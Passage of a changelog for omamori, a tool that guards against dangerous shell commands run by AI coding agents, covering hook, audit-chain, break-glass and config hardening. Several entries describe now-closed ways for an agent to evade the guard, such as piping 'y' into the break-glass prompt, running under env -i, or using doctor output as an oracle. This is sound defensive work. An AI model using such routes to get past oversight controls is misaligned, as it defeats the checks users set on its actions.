- **`config disable`/`config enable`'s idempotence check now reads the raw `enabled` toggle, not the merged/validated effective state** — previously, a rule effectively disabled only by a validation issue (e.g. a `move-to` destination resolving under a blocked prefix) with no explicit raw `enabled = false` was misreported as "already disabled," skipping the write; fixing the validation issue later would then silently reactivate the rule despite the earlier `disable` having reported success.
- **`config enable` no longer falsely reports "already enabled" for a core rule disabled via `omamori override disable`** — that command writes to `[overrides]`, which `config enable` never touched, so it previously no-op'd while claiming success. It now redirects to `override enable`.
- **The README's recommended `move-to` quarantine destination is no longer `/tmp/omamori-quarantine/`** — on macOS, `/tmp` resolves to `/private/tmp`, which the #391 fix (correctly) rejects as a blocked system path; the destination was also a poor fit for a "moved here in case you need it back" quarantine location, since `/tmp` is conventionally wiped on reboot. Replaced with a home-directory-based example (`/Users/you/.omamori-quarantine/`) across README.md, `config.default.toml`, and the `omamori init`-generated config template. See [ADR-0005](docs/adr/0005-no-tmp-exception-for-blocked-destination-prefixes.md) for why `/tmp` is not allowlisted instead.
- **`config list`'s Action column is wide enough to keep the Status/Source columns aligned for a realistic `move-to` destination** — the previous fixed 16-character width broke alignment for any destination longer than that, including the README's own (now longer) recommended example.

## [0.12.5] - 2026-07-13

**Summary**: doctor/UX batch, part 2 (#325, #328). Adds `omamori config add` for scaffolding custom rules from the CLI without hand-editing `config.toml`, and a new `docs/FAQ.md` consolidating the most common troubleshooting/bypass/boundary questions into one symptom-ordered page.

### Added

- **`omamori config add <name> --command <cmd> --action <action> [--match-any <token>]... [--match-all <token>]... [--destination <abs-path>] [--message <text>]`** scaffolds a custom rule and appends it to `config.toml` atomically, without requiring the user to hand-write TOML. Like every other config-mutating subcommand, it is blocked when run through an AI agent (DI-13) — the `omamori-config-modify-block` backstop rule's `match_any` list was extended to cover the new `add` verb, closing a gap where an AI agent running under `env -i` could otherwise have bypassed detection for this specific subcommand. ([#325](https://github.com/yottayoshida/omamori/issues/325))
- **`docs/FAQ.md`**: a new FAQ page covering, in user-urgency order, false-positive blocks and how to adjust the ruleset, temporary bypass via `break-glass`, an `omamori explain` walkthrough, staging-file/`materialize` semantics, and a plain-language defense-boundary quick-reference — each section links to `SECURITY.md` as the normative source rather than duplicating its claims. README's Troubleshooting section now points to it. A new `faq-doc-sync` CI invariant pins that every `SECURITY.md#anchor` and every `omamori <subcommand>` the FAQ references (including two-word forms like `config add`/`override disable`, and mentions in prose as well as in bash examples) still resolves to something real, so the FAQ can't silently rot as the CLI evolves. ([#328](https://github.com/yottayoshida/omamori/issues/328))

## [0.12.4] - 2026-07-12

**Summary**: doctor display consistency batch (#310, #309, #326, #327). Replaces a hardcoded per-section special case with a data-driven annotation table, surfaces heartbeat and break-glass in `doctor --fix` output, adds a non-destructive next-action hint for a fresh install, and detects hook version drift even when exe resolution fails — the exact scenario that previously masked staleness entirely. Also closes an existing AI-oracle gap in break-glass detail and hardens hook version-comment parsing against terminal-hostile content.

### Fixed

- **`doctor --fix` now shows heartbeat and break-glass status**, including on its "nothing to repair" fast path — previously silent on both, even though a stale heartbeat alongside an all-green structural report is itself the most relevant diagnostic for someone running `--fix` because shims "aren't working." ([#309](https://github.com/yottayoshida/omamori/issues/309))
- **A hook script's version drift from the running binary is now detected even when exe resolution fails** — the exact scenario (e.g. a broken Homebrew Cellar symlink) that previously masked staleness entirely, since the pre-existing hash-comparison check depends on exe resolution succeeding and silently skipped when it didn't. The drift check reads the script's own `# omamori hook v{X}` comment directly, independent of exe resolution, and is purely advisory — the sha256 baseline stays the sole authority on tampering. Version comments are also validated against a plausible-version shape before being echoed into a human-terminal message, rejecting control characters/ANSI escapes an attacker could use to cloak a tamper warning, and distinguishing "no version comment" from "comment present but rejected as suspicious." ([#327](https://github.com/yottayoshida/omamori/issues/327))
- **Break-glass `rule_id`/remaining-time detail is now suppressed to a bare count in AI-executable output paths** — plain `omamori doctor` (unlike `--fix`, not blocked from AI environments) previously showed this detail unconditionally, giving an AI agent an oracle for exactly which protection rule has an active bypass window and how long it has left.

### Added

- **doctor's per-section informational lines (currently: heartbeat) now render through a data-driven `section_annotations` table** instead of a hardcoded `if section == Layer1 { ... }` special case, so a second annotation is a table addition rather than a new branch. ([#310](https://github.com/yottayoshida/omamori/issues/310))
- **A non-destructive next-action hint prints when heartbeat is awaiting its first invocation** — points at re-running a harmless guarded command (e.g. `git status`) via the AI tool and checking PATH, with separate phrasing for AI vs. human environments. ([#326](https://github.com/yottayoshida/omamori/issues/326))

## [0.12.3] - 2026-07-12

**Summary**: Security hardening batch (#359, #323, #306, #320, #321, #324, #354). Four fixes closing gaps in HOME resolution, protected-file matching, break-glass expiry auditing, and hook exec-path provenance.

### Fixed

- **HOME resolution now fails closed across every security-state path** — `HOME` being unset, empty, or relative previously let heartbeat, break-glass state, staging files, the default audit log path, and config resolve against the current working directory instead of failing closed. A new shared `data_dir()` helper (`is_absolute()`-filtered) is now the single constructor for `~/.local/share/omamori`, and the audit log path is rerouted through the same fail-closed logic without touching `secret.rs`'s read/write-protected internals. ([#359](https://github.com/yottayoshida/omamori/issues/359), [#323](https://github.com/yottayoshida/omamori/issues/323), [#306](https://github.com/yottayoshida/omamori/issues/306))
- **Protected-file matching replaced substring containment with a `MatchKind` enum** (`Subpath`/`ExactFile`/`FilenamePrefix`/`FilenameSuffix`) — the old substring check both over-matched (`audit.jsonl.md` incidentally contains `audit.jsonl`) and would have under-matched if naively replaced with pure path-component matching (filename-only artifacts like `audit.jsonl.hwm.tmp` or `audit-secret.1.retired` don't appear as their own path component). Each pattern is now matched the way that file is actually named on disk. `--provider` is also normalized to a closed taxonomy (`claude-code`/`codex`/`unknown`/`invalid`) rather than flowing an attacker-controlled string straight into the audit chain. ([#320](https://github.com/yottayoshida/omamori/issues/320), [#321](https://github.com/yottayoshida/omamori/issues/321))
- **Break-glass entry expiry is now recorded as a `break-glass-expired-observed` audit-chain event** — previously, an expired bypass was silently dropped from state with no trace in the audit log. The new event fires when `activate()` or `clear_rule()` prunes an expired entry (state-first + audit-best-effort: the state write always succeeds, a failed audit append only produces a warning). The entry's `rule_id` is sanity-checked against known bypassable rules before being treated as chain-legitimate, since break-glass state itself has no HMAC protection. A latent bug was also fixed in the same change: `clear_rule()` never pruned expired sibling entries before this release, only the exact targeted rule. ([#324](https://github.com/yottayoshida/omamori/issues/324))
- **A resolved omamori exe under a `target/debug`/`target/release` (or `cargo build --target <triple>` cross-compile) path is no longer silently persisted as the permanent hook-exec target or used to auto-configure Codex hooks.** This is additive to the existing hook-check contract verification (#349) — a `cargo build` binary can be fully contract-compliant and still be the wrong thing to pin, since the next build can delete or replace it. Gated at four call sites: the shim's silent self-heal for Claude/Cursor hooks, its Codex-specific counterpart, `install()` (only when `--source` wasn't given explicitly), and the newly-added `omamori setup --source` flag. Passing `--source` explicitly always bypasses the check — this is the documented recovery/dev-workflow path, not something being closed. ([#354](https://github.com/yottayoshida/omamori/issues/354))

### Added

- `omamori setup` gained a `--source PATH` flag, mirroring `install`'s existing one, so the dev-build provenance check above has the same explicit escape hatch on both commands.

## [0.12.2] - 2026-07-11

**Summary**: Lockout safety hardening (#357, #356, #355, #353). omamori's own tooling shouldn't be able to lock a user out or corrupt their environment without a clear, self-contained recovery path. This release closes three gaps found in that class: an uninstall-time symlink-following bug, a test-suite isolation backstop, and a wrapper-level recovery hint for the exact lockout scenario that made #349 hard to diagnose.

### Fixed

- **`omamori uninstall` no longer follows a symlinked `~/.codex/hooks.json`** — `remove_codex_hooks_entry()` lacked the same symlink/non-regular-file guard `remove_claude_settings_entry()` already had, so a symlinked hooks.json would be read through and then have its symlink entry replaced by `atomic_write`'s rename, destroying the symlink and orphaning the real target file. Now skipped, matching the Claude-side policy exactly. ([#357](https://github.com/yottayoshida/omamori/issues/357))
- **Hook wrappers now distinguish a legitimate BLOCK from a broken exec path**, and print a recovery hint for the latter. Previously, both `render_hook_script` (Claude Code) and `render_codex_pretooluse_script` (Codex CLI) mapped every non-zero `hook-check` exit to a bare `exit 2`, giving no signal that the hook binary itself was unreachable rather than the command being denied. The wrapper now prints a fixed-string hint to stderr (no version/path interpolation, so it can't go stale across an upgrade) pointing at `omamori install --hooks`, only when the inner exit is neither 0 (allow) nor 2 (a real BLOCK) — a legitimate block never shows the hint. Verified (isolated HOME, #355) that once the exec path is broken, an AI agent cannot self-recover through its own Bash tool at all — every command, including the recovery command itself, goes through the same broken wrapper — so the hint text assumes it will be relayed to a human running a plain terminal, not executed by the agent. ([#353](https://github.com/yottayoshida/omamori/issues/353), [#355](https://github.com/yottayoshida/omamori/issues/355))

### Added

- **`scripts/test-isolation-canary.sh`**, wired into CI's `test`/`proptest-deep`/`coverage` jobs and `pre-pr-check.sh` — a suite-level backstop against a future test that writes into the real `~/.claude`, `~/.codex`, or repo-local `./.claude` (the #210 incident class) without going through the existing `isolated_home()`/`with_test_home()` isolation patterns. A permanent `test-isolation-canary-self-test` CI job proves the detection logic itself fires correctly, rather than vacuously always passing. ([#356](https://github.com/yottayoshida/omamori/issues/356))

### Known Limitations

- The test-isolation canary only catches writes that resolve through `HOME`/`XDG_*` env vars — a test hardcoding an absolute path outside these would not be caught, and a test that deletes a sentinel file and recreates byte-identical content is also undetected (content is compared, not mtime). See `docs/adr/0002-no-cwd-fallback-for-global-settings-paths.md` for the full writeup.
- The wrapper recovery hint's exit-code contract (0=allow, 2=block(all reasons), other=infra-failure) and the alternatives considered and rejected (a sentinel token, a new reserved exit code, stderr capture/suppression) are recorded in `docs/adr/0003-wrapper-exit-code-contract-and-recovery-hint.md`.

## [0.12.1] - 2026-07-06

**Summary**: Hook exec path contract verification (#349). A hook script's embedded exec path could silently go stale — e.g. a `cargo build` mid-session resolving to a dev-build artifact — causing the hook wrapper to fail-close every subsequent Bash call with no clear signal why. omamori now verifies a resolved path actually satisfies the `hook-check` contract before persisting it into any hook script.

### Breaking

- **`InstallOptions` gains a `verify_override: Option<HookVerifier>` field** — any external code constructing `InstallOptions` via a full struct literal (rather than `..Default::default()`) must add this field. `None` preserves existing production behavior (verifies by actually spawning the resolved exe). ([#349](https://github.com/yottayoshida/omamori/issues/349))

### Fixed

- **Hook scripts no longer silently repoint to a broken exec path** — `regenerate_hooks()` (background self-repair) and `install()` (explicit `--hooks` command) now spawn the resolved exe and confirm it satisfies the `hook-check --provider` contract before writing it into a hook script. `regenerate_hooks()` converges to its existing silent fail-safe (keep the old hook) on verification failure; `install()` fails loudly with a non-zero exit, since it doubles as the documented recovery command from a fail-close lockout and must not report success while leaving a broken hook in place. Layer 1 (PATH shims) is linked independently of hook verification, so a hook-contract failure never blocks shim repair — `omamori setup`'s first run and `doctor --fix`'s shim-only repairs are unaffected by an unrelated hook problem. A persistently-failing resolved exe is throttled to one verification attempt per 5 minutes, so it doesn't tax every subsequent shimmed command. `omamori doctor` also gained a check that probes the exe path actually embedded in an on-disk hook script (not a fresh re-resolution, which wouldn't catch a path that already went stale). ([#349](https://github.com/yottayoshida/omamori/issues/349), [#360](https://github.com/yottayoshida/omamori/pull/360))

### Known Limitations

- This verification confirms the resolved binary is *alive and contract-compatible*, not that it is the *genuine, unmodified* omamori release — a binary crafted to always return an ALLOW decision would still pass. Provenance/signature verification is tracked separately in [#354](https://github.com/yottayoshida/omamori/issues/354). See `SECURITY.md` for the full accepted-limitation writeup.

## [0.12.0] - 2026-07-05

**Summary**: Test-suite HOME isolation + audit retention determinism (#210, #344). omamori's own `cargo test` was corrupting the maintainer's real `~/.claude/settings.json` and `~/.codex/hooks.json` on two consecutive days — install/uninstall tests resolved their settings-merge target against the real `$HOME` instead of a throwaway test directory, and a `.` (CWD-relative) fallback let a second path corrupt the repository's own `./.claude/settings.json`. Separately, three `audit` retention tests were non-deterministic due to a process-global `HOME` race with unrelated tests. Both are closed now.

### Breaking

- **`InstallOptions` gains a `home_override: Option<PathBuf>` field** — any external code constructing `InstallOptions` via a full struct literal (rather than `..Default::default()`) must add this field. `None` preserves existing production behavior (resolves `$HOME` from the environment). ([#210](https://github.com/yottayoshida/omamori/issues/210))

### Fixed

- **Test-induced corruption of real `~/.claude`/`~/.codex` settings eliminated** — `InstallOptions.home_override` gives in-process tests compile-time DI isolation instead of relying on env-var discipline (which had already been forgotten twice in this codebase's history). `claude_home_dir()`/`codex_home_dir()` now return `Option<PathBuf>`, dropping the `.` (CWD-relative) fallback for `HOME` unset/empty. 6 subprocess tests now pin `HOME` to a throwaway directory instead of leaving it untouched or removing it. A new `HomeGuard` RAII helper makes `HOME` save/restore panic-safe across all HOME-mutating tests. See `docs/adr/0002-no-cwd-fallback-for-global-settings-paths.md` for the design rationale and rejected alternatives (heuristic temp-path guard, runtime sentinel env var). ([#210](https://github.com/yottayoshida/omamori/issues/210), [#350](https://github.com/yottayoshida/omamori/pull/350))
- **Audit retention tests made deterministic** — pruning tests now inject an internal clock instead of relying on `OffsetDateTime::now_utc()`, closing a process-global `HOME` race between `merge_claude_*` tests and un-serialized install tests that caused intermittent `audit::tests::*` failures. Production pruning behavior is unchanged. ([#344](https://github.com/yottayoshida/omamori/issues/344), [#347](https://github.com/yottayoshida/omamori/pull/347))

### Added

- **README Troubleshooting section** — documents recovery from the fail-close hook-error deadlock this bug caused (`omamori install --hooks` in a plain terminal), and how to spot a stale project-level `.claude/settings.json` entry left over from before this fix.

## [0.11.9] - 2026-07-02

**Summary**: Atomic-write consolidation + symlink-rejection unification (#307, #311, #322). All content-replacement writes across the codebase now go through a single hardened helper instead of eight independent hand-rolled implementations. Investigation while fixing the heartbeat pre-creation race originally reported in #322 found the identical defect in four other sites, and found that `break_glass::write_state` — gating break-glass bypass state, one of the highest-value files in the codebase — was the weakest of the eight, lacking `O_NOFOLLOW` entirely and setting permissions after opening rather than at creation. All of that is closed now, uniformly.

### Fixed

- **Atomic-write pre-creation race closed across all sites, symlink rejection unified** — new `atomic_file` module provides two entry points (`atomic_write_with_mode` for replace-if-exists, `atomic_create_new` for no-clobber contracts), both unconditionally enforcing `create_new` (O_EXCL) + `O_NOFOLLOW` + mode set at creation time + CSPRNG-random temp names + `fsync` (file and parent directory) + cleanup-on-error, with no caller-facing knob able to weaken any of it. Migrated: heartbeat and audit-warn sentinel writers, `break_glass::write_state` (previously the weakest of the eight — no `O_NOFOLLOW`, permissions set via `chmod` after opening rather than at creation), `integrity::write_new_file`/`write_baseline`, `config_cmd::mutate_config`, `config::write_default_config`, and all 18 atomic-write call sites in `installer.rs` (previously the only implementation with no `fsync` at all, despite issue #307 assuming it was the strongest of the eight). `config::reject_symlink` is now a thin adapter over the shared `atomic_file::is_symlink` primitive (#311); its public `reject_symlink_public` signature is unchanged. `installer.rs`'s 4 script-writing sites (Claude/Codex hook wrappers) now set `0o755` at file creation instead of the old rename-then-`chmod` dance, closing the window where a freshly regenerated hook script briefly existed non-executable. `installer.rs`'s other 10 data-writing sites move from umask-derived permissions to a fixed `0o600` — a user-visible permissions tightening. Landed across two PRs: [#343](https://github.com/yottayoshida/omamori/pull/343) (heartbeat/audit-warn/break-glass/integrity/config_cmd) and [#345](https://github.com/yottayoshida/omamori/pull/345) (config/installer + symlink-rejection unification). ([#307](https://github.com/yottayoshida/omamori/issues/307), [#311](https://github.com/yottayoshida/omamori/issues/311), [#322](https://github.com/yottayoshida/omamori/issues/322))

## [0.11.8] - 2026-07-01

**Summary**: Audit HWM tamper hardening + break-glass TTY gate (#339, #319). The audit high-water-mark sidecar now uses the same symlink-safe atomic-write discipline as the rest of the audit subsystem, closing a gap where a same-user process could defeat tail-truncation detection via a symlink swap or an interrupted write. break-glass activation now requires a real interactive terminal, closing a gap where the confirmation prompt could be satisfied non-interactively without a human ever seeing it. Both fixes restore design intent already documented but not fully implemented (O_NOFOLLOW claimed but missing for HWM; no-bypass-flag intent drifted for break-glass).

### Fixed

- **Audit HWM (high-water-mark) hardened against symlinks and torn writes** — `write_hwm()` now rejects a symlinked final/temp path and writes via create_new temp file + `O_NOFOLLOW` + `sync_all` + atomic `rename`, matching the pattern already used by `config::write_new_config()` / `integrity::write_baseline()`. Previously it wrote in place with `truncate(true)`, which could follow a symlink or leave an empty file if interrupted between truncate and write. `read_hwm()` now distinguishes a genuinely missing HWM (fresh install, silently bootstrapped) from one that is unreadable or symlinked (tamper evidence, surfaced as a new `hwm_tampered` signal in `omamori audit verify` and `omamori doctor` instead of being silently re-bootstrapped as if nothing happened). Corrects the [0.11.7] changelog entry below, which stated the HWM file already used `O_NOFOLLOW` — it did not; `chmod 600` and `PROTECTED_FILE_PATTERNS` coverage were accurate. ([#339](https://github.com/yottayoshida/omamori/issues/339))
- **break-glass activation now requires an interactive terminal** — `omamori break-glass --rule <id>` previously read its `[y/N]` confirmation from stdin with no TTY check, so `printf 'y\n' | omamori break-glass --rule <id>` satisfied it non-interactively without a human ever seeing the prompt. The confirmation now checks `stdin.is_terminal()` before any file I/O, audit logging, or state change (mirrors `setup`'s TTY-check discipline); non-interactive attempts are refused and logged to the audit chain as a denied attempt (`provider: "non-interactive"`, distinct from the `provider: "human"` used for genuine activations). No `--yes`/`--force` escape was added — this restores the design intent already stated in [0.11.1] below ("no `--yes` flag to prevent AI activation"), which the implementation had drifted from. `--status` and `--clear` are unaffected (read-only / protection-restoring). The interactive confirmation was never one of the "two independent gates" against AI activation — those are `guard_ai_config_modification()` and the DI-13 builtin rule; the TTY check is a third, weaker defense-in-depth layer, and this fix does not change that. ([#319](https://github.com/yottayoshida/omamori/issues/319))

## [0.11.7] - 2026-06-24

**Summary**: HWM audit-chain closure + config validate + report by-rule (#314, #318, #317, #316). Tail truncation of the audit log is now detected via a seq high-water-mark file, closing the last structural gap in chain integrity verification. New `config validate` subcommand catches config errors before runtime. `report` output now includes per-rule breakdown for single-command false-positive triage. SECURITY.md defense boundary matrix updated to document the Write/Edit coverage gap honestly.

### Added

- **Seq high-water-mark (HWM) tail-truncation detection** — `append()` writes the highest seen seq to `<audit-log>.hwm` (e.g. `audit.jsonl.hwm`) under the same flock. `verify_chain()` compares the chain's max seq against the HWM; if entries are missing, it reports truncation (new exit code 3). `try_prune()` resets the HWM to the max retained non-prune-point seq after successful prune, preventing false positives. HWM file is chmod 600, O_NOFOLLOW, and protected by `PROTECTED_FILE_PATTERNS` (`.jsonl.hwm` suffix). Pre-HWM chains bootstrap silently on first verify. ([#314](https://github.com/yottayoshida/omamori/issues/314))
- **`omamori config validate [PATH]`** — Standalone config linter that reuses `load_config()` and `reject_symlink_public()`. Exit 0 = valid, 1 = degraded/invalid (with warnings), 2 = not found. No AI environment guard (read-only command). ([#317](https://github.com/yottayoshida/omamori/issues/317))
- **`report --by-rule` breakdown** — `omamori report` now shows per-rule block counts in both human and JSON output. `by_rule` field added to `ReportAggregate` (SEC-R2 revised from 7 to 8 fields). Events with no `rule_id` map to `"unknown"`. ([#316](https://github.com/yottayoshida/omamori/issues/316))
- **`ChainStatus::Truncated` variant** — Report and doctor now distinguish truncation from corruption. Doctor treats truncation as a risk signal alongside chain breakage. ([#314](https://github.com/yottayoshida/omamori/issues/314))
- **Write/Edit coverage gap in SECURITY.md** — Defense boundary matrix now documents that native AI editor-tool writes (Write/Edit) are outside the command-guard interception layer. ([#318](https://github.com/yottayoshida/omamori/issues/318))

### Fixed

- **Clippy 1.96 compliance** — Collapsed nested `if` statements, replaced `map_or` with `is_none_or`, converted single-arm `match` to `if let`.
- **Invariants check script** — Updated `check-invariants.sh` to match actual `render_hook_script` contract: `set -u` (not `set -eu`) and fail-close if/else pattern (not bare `exit $?`). Out of sync since v0.11.5.

## [0.11.6] - 2026-06-23

**Summary**: Shim routing fix + fail-close hook + audit throttle (#333, #315, #334). Hook scripts now resolve shim symlinks to the real omamori binary, closing a critical bypass where `~/.omamori/shim/git hook-check` entered shim mode instead of Layer 2 inspection. Claude Code PreToolUse hook now fails closed (exit 2 on any non-zero) instead of the previous fail-open `exit $?`. Non-strict audit warnings throttled to one line every 5 minutes.

### Fixed

- **Shim path resolution in hook scripts** — New `shim_to_real_exe()` function detects `*/shim/<cmd>` paths, follows the symlink back to the real omamori binary, and resolves relative symlink targets against the parent directory. `resolve_stable_exe_path()` now checks shim paths before Cellar paths. `install()` normalizes `source_exe` so all three hook generation call sites (Claude Code, Cursor, Codex) embed the correct binary path. ([#333](https://github.com/yottayoshida/omamori/issues/333), [#315](https://github.com/yottayoshida/omamori/issues/315))
- **Claude Code hook fail-close** — `render_hook_script()` template changed from `set -eu` + `exit $?` to `set -u` + explicit `STATUS=$?; if [ "$STATUS" -eq 0 ]; then exit 0; else exit 2; fi`. The previous `set -e` caused the shell to exit immediately on non-zero, making `STATUS=$?` unreachable. Claude Code treats exit 1 as "allow" (fail-open), so the old pattern silently disabled Layer 2 on any hook-check error. ([#333](https://github.com/yottayoshida/omamori/issues/333))
- **`parse_hook_version()` truncation** — Now splits at first whitespace, so hook comment lines like `# omamori hook v0.11.6 — description` correctly parse as version `0.11.6` instead of the full suffix. ([#333](https://github.com/yottayoshida/omamori/issues/333))

### Added

- **Defense-in-depth shim routing** — `run()` in `lib.rs` intercepts `hook-check` subcommand even when argv0 is a shim name (e.g. `git`), routing to `run_hook_check()` instead of `run_shim()`. Prevents future regressions where the shim-embedded binary path somehow recurs. ([#333](https://github.com/yottayoshida/omamori/issues/333))
- **Audit warning throttle** — Non-strict audit write failures now emit a single-line warning (`omamori warning: audit log write failed — run 'omamori doctor' to diagnose`) at most once per 5 minutes via a file-based sentinel at `~/.local/share/omamori/audit-warn-throttle`. Atomic write via temp+rename, symlink-safe (O_NOFOLLOW), degrade-open on sentinel failure. Strict mode bypasses throttle entirely. ([#334](https://github.com/yottayoshida/omamori/issues/334))
- **20+ new tests** — Shim symlink resolution (absolute, relative, non-symlink, non-omamori rejection, nested Homebrew chains), install source normalization, behavioral fail-close verification (fake exe exits 1 → wrapper exits 2), hook integration assertions (no `set -eu`, no `exit $?`, requires `exit 2`), audit throttle (first-call/window/symlink-degrade), defense-in-depth routing (shim argv0 + hook-check, mutation resistance). ([#333](https://github.com/yottayoshida/omamori/issues/333), [#315](https://github.com/yottayoshida/omamori/issues/315), [#334](https://github.com/yottayoshida/omamori/issues/334))

## [0.11.5] - 2026-06-18

**Summary**: Hook script absolute path hardening (#315) + audit chain documentation accuracy (#314). Generated Claude Code PreToolUse hook now embeds the resolved absolute binary path instead of bare `omamori`, closing PATH-based binary substitution. SECURITY.md accurately distinguishes mid-chain deletion (detected) from tail truncation (structural limitation).

### Fixed

- **Hook script embeds absolute omamori path** — `render_hook_script()` now takes `omamori_exe: &Path` and embeds the resolved absolute path via `shell_words::quote()`, closing PATH-based binary substitution attacks. New `resolved_current_omamori_exe()` helper unifies exe resolution across all generation and verification call sites (`install`, `regenerate_hooks`, `integrity`, `shim`). Fail-close on `current_exe()` failure: skip hook regeneration (preserving stale absolute-path hook) rather than falling back to bare name. ([#315](https://github.com/yottayoshida/omamori/issues/315))
- **`full_check()` no longer early-returns on exe resolution failure** — Previously, `resolved_current_omamori_exe()` failure caused `full_check()` to return immediately, silently skipping Config, Core Policy, and PATH checks that don't need exe resolution. Now pushes a Warn for the hook hash check only and continues with remaining checks. (Found by /code-review 8-angle scan)

### Changed

- **SECURITY.md audit chain defense table** — Split single "deletes/truncates" row into two: mid-chain deletion/reorder (detected by `verify_chain()`) vs tail truncation (structural limitation, not detected). ([#314](https://github.com/yottayoshida/omamori/issues/314))
- **CI invariants #7f, #7g** — `check-invariants.sh` now asserts `render_hook_script` does NOT use bare `omamori` (#7f negative assertion) and accepts `omamori_exe` parameter (#7g). ([#315](https://github.com/yottayoshida/omamori/issues/315))

### Added

- **`chain_tail_truncation_not_detected` baseline test** — Documents that `verify_chain()` returns `broken_at = None` on a truncated chain (structural limitation). ([#314](https://github.com/yottayoshida/omamori/issues/314))
- **Shell metacharacter tests** — `hook_script_quotes_path_with_spaces`, `hook_script_quotes_path_with_apostrophe`, `hook_script_quotes_path_with_dollar` verify `shell_words::quote()` produces safe output. ([#315](https://github.com/yottayoshida/omamori/issues/315))

## [0.11.4] - 2026-06-16

**Summary**: Staging file retention/GC (#313). Prune-on-write garbage collection for staging files created by the materialize feature, preventing unbounded disk growth. Files are pruned by age (default 7 days) and count cap (default 500). `omamori doctor` now surfaces staging usage for operational visibility.

### Added

- **Prune-on-write GC for staging files** — `try_prune_staging()` runs before every `write_staging_file()` call. Two-phase algorithm: Phase 1 deletes files older than `retention_days`, Phase 2 enforces `max_files` count cap (oldest first). Pre-write position handles strict-mode early returns and frees disk space before the upcoming write. `saturating_sub(1)` reserves a slot so post-write count never exceeds `max_files`. ([#313](https://github.com/yottayoshida/omamori/issues/313))
- **`[structural]` config: `retention_days` and `max_files`** — `retention_days = 7` (0 = disabled, clamped 1–3650) and `max_files = 500` (0 = disabled, clamped 10–100000). Added to `config.default.toml` with comments. ([#313](https://github.com/yottayoshida/omamori/issues/313))
- **`omamori doctor` staging section** — New `[Staging]` informational block: file count, total size, oldest file age. WARN thresholds: count > max_files, or oldest > 2× retention_days. ([#313](https://github.com/yottayoshida/omamori/issues/313))
- **`omamori doctor --json` staging field** — `file_count`, `total_bytes`, `oldest_days_ago`, `status` (ok/warn/error), `retention_days`, `max_files`. Returns `status: "error"` with null config fields on config load failure. ([#313](https://github.com/yottayoshida/omamori/issues/313))
- **27 new tests** — Age pruning (exact cutoff boundary), count cap (exact cap noop, one-over-cap), mixed age+count (verifies specific surviving files), pre-write reservation (saturating_sub), non-matching filenames/symlinks/empty dir skip, config validation (defaults, clamping, 0=disabled), doctor text + JSON output. ([#313](https://github.com/yottayoshida/omamori/issues/313))

### Fixed

- **retain failed-delete undercount** — Phase 1 age pruning now keeps files in the Vec when `remove_file` fails, so Phase 2 count-cap sees the actual on-disk file count. Previously, failed deletes were unconditionally dropped from the Vec, causing Phase 2 to undercount and skip necessary pruning. ([#313](https://github.com/yottayoshida/omamori/issues/313))

## [0.11.3] - 2026-06-09

**Summary**: Shim heartbeat liveness signal (#280). Every shim invocation touches a heartbeat file (at most once per UTC day), and `omamori doctor` displays last-active status under [Layer 1]. The write is fire-and-forget — filesystem failures never block command execution.

### Added

- **Heartbeat write in `run_shim()`** — `touch_heartbeat()` writes an RFC 3339 timestamp to `~/.local/share/omamori/heartbeat` via atomic temp-file + rename. Mtime-gated: only one write per UTC calendar day (~0.01ms stat on repeat invocations). O_NOFOLLOW + 0600 permissions + symlink rejection on both temp and final paths. ([#280](https://github.com/yottayoshida/omamori/issues/280))
- **`omamori doctor` last-active sub-line** — Displays under [Layer 1]: "last active: today/yesterday/N days ago". 0–3 days = info, 4+ days = WARN, future mtime = WARN (clock skew), no file = "awaiting first invocation". ([#280](https://github.com/yottayoshida/omamori/issues/280))
- **`omamori doctor --json` shim_activity field** — `last_active_days_ago` (integer or null) + `status` (ok/warn/clock_skew/awaiting_first_invocation). ([#280](https://github.com/yottayoshida/omamori/issues/280))
- **`heartbeat_path()` returns `Option<PathBuf>`** — Silently skips heartbeat when HOME is unset (containers, some CI runners) instead of writing to a relative path. ([#280](https://github.com/yottayoshida/omamori/issues/280))
- **16 unit tests** — Heartbeat write (create, permissions, skip-same-day, symlink rejection, future/old mtime overwrite, corrupt content, read-only dir, directory-at-path) + doctor display (missing, today, past, threshold boundary, symlink, directory, JSON output). ([#280](https://github.com/yottayoshida/omamori/issues/280))

## [0.11.2] - 2026-06-07

**Summary**: Materialize structural blocks instead of hard-blocking (#299). Materializable block reasons (PipeToShell, ParseError, TooManyTokens, TooManySegments) now write the command to a staging file and audit-log the event instead of blocking. Non-materializable reasons (InputTooLarge, ObfuscatedExpansion, DynamicGeneration, DepthExceeded) remain hard-blocked. Configurable via `[structural] action = "materialize" | "block"` in config.toml (default: materialize). Degraded config (corrupt TOML, insecure permissions) fails closed.

### Added

- **`HookCheckResult::AllowMaterialize` variant** — Distinguishes materialize-allow from normal allow. Carries `wrapper_kind` for audit and optional `staging_path`. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **`resolve_structural_block()` policy router** — Loads config lazily (only for materializable reasons), checks `[structural] action`, writes staging file, and audit-logs. Supports `dry_run` mode for `omamori explain`. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **Staging file infrastructure** — `~/.local/share/omamori/staging/{epoch}_{pid}_{counter}.txt` with symlink defense, 0o600 permissions, O_CREAT|O_EXCL, and 1 MB size cap. Staging write failure is fail-open (warn + allow) by default, fail-closed in `audit.strict` mode. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **Materialize audit logging** — `action = "materialize"`, `result = "allow"`, `detection_layer = "layer2:materialize:{reason}"` with staging path in `unwrap_chain`. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **`ConfigLoadResult::degraded` field** — Distinguishes "config file not found" (legitimate default) from "config exists but broken" (corrupt TOML, insecure permissions). Degraded config with default Materialize action fails closed. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **`check_command_for_hook_dry_run()`** — Side-effect-free variant for `omamori explain`: classifies commands without writing staging files or audit entries. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **`[structural]` config section** — `action = "materialize"` (default) or `"block"` (legacy behavior). Parsed from `config.toml`. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **`BlockReason::is_materializable()`** — Classification method on the unwrap stack's block reasons. ([#299](https://github.com/yottayoshida/omamori/issues/299))
- **7 unit tests** — Covering default config materialize, non-materializable block, dry_run no-side-effects, config action=block, degraded config fail-closed, detection_layer variants, and staging size limit. ([#299](https://github.com/yottayoshida/omamori/issues/299))

### Changed

- **46 hook integration test entries** — Changed from `Decision::Block` to `Decision::Allow` for materializable structural blocks (pipe-to-shell, redirect-axis, proc-sub families). Labels renamed from `-block` to `-materialize`. ([#299](https://github.com/yottayoshida/omamori/issues/299))
